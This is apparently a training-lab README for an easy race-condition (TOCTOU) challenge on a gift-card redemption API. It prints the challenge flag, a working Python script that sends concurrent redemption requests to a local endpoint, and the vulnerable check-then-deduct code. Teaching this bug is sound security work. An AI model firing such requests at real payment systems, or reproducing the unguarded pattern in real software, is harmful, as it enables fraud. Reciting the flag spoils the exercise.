# Race Condition (TOCTOU) — Easy

**Category:** 08-business-logic
**Flag:** `FLAG{race_condition_easy_ok}` (returned once more than $100 has been redeemed from a $100 card)

## Objective

Fire several redemption requests for the same card at the same time.

## Run

```bash
./run.sh   # port 16201
```

## Python (concurrent requests)

```python
import json, urllib.request, concurrent.futures

def fire(_):
    body = json.dumps({"code": "GIFT100", "amount": 100}).encode()
    req = urllib.request.Request("http://localhost:16201/api/redeem", data=body,
                                  headers={"Content-Type": "application/json"}, method="POST")
    return urllib.request.urlopen(req).read().decode()

with concurrent.futures.ThreadPoolExecutor(max_workers=5) as ex:
    for r in ex.map(fire, range(5)):
        print(r)
```

## The Bug

```js
if (card.balance < amount) return res.status(400)...;   // check
await delay(50);                                          // 🚨 gap — nothing holds the card during this
card.balance -= amount;                                    // use
```

All five requests arrive while `card.balance` is still 100 — each one
independently passes the check before any of them finishes writing
back the new balance. The card ends up drained several times over.
